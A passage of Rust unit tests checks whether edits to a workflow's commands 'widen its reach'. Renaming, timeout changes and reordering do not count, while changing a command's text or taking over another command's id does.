            ("name cleared", |c| c.name.clear()),
            ("timeout", |c| {
                c.timeout_minutes = MAX_COMMAND_TIMEOUT_MINUTES
            }),
            ("timeout shortened", |c| c.timeout_minutes = 1),
            ("stop on failure", |c| {
                c.stop_on_failure = !c.stop_on_failure
            }),
        ];
        for (what, change) in changes {
            for index in 0..2 {
                let mut new = old.clone();
                change(&mut new.commands[index]);
                assert_ne!(new, old, "{what} should change the workflow");
                assert!(!widens_reach(&old, &new), "{what} of command {index}");
            }
        }
    }

    #[test]
    fn a_command_is_matched_by_its_id_not_by_where_it_sits() {
        let presets = presets();
        let old = with_commands(&presets);
        // The same two commands swapped in the list are not new.
        let mut new = old.clone();
        new.commands.swap(0, 1);
        assert!(!widens_reach(&old, &new));
        // One that took over the other's id with its own text is.
        let mut new = old.clone();
        new.commands[0].id = old.commands[1].id;
        assert!(widens_reach(&old, &new));
        // Commands that widen are caught beside harmless changes.
        let mut new = old.clone();
        new.name = "Renamed".to_string();
        new.commands[0].name = "Renamed".to_string();
        assert!(!widens_reach(&old, &new));
        new.commands[1].command = "something else".to_string();
        assert!(widens_reach(&old, &new));
    }
}
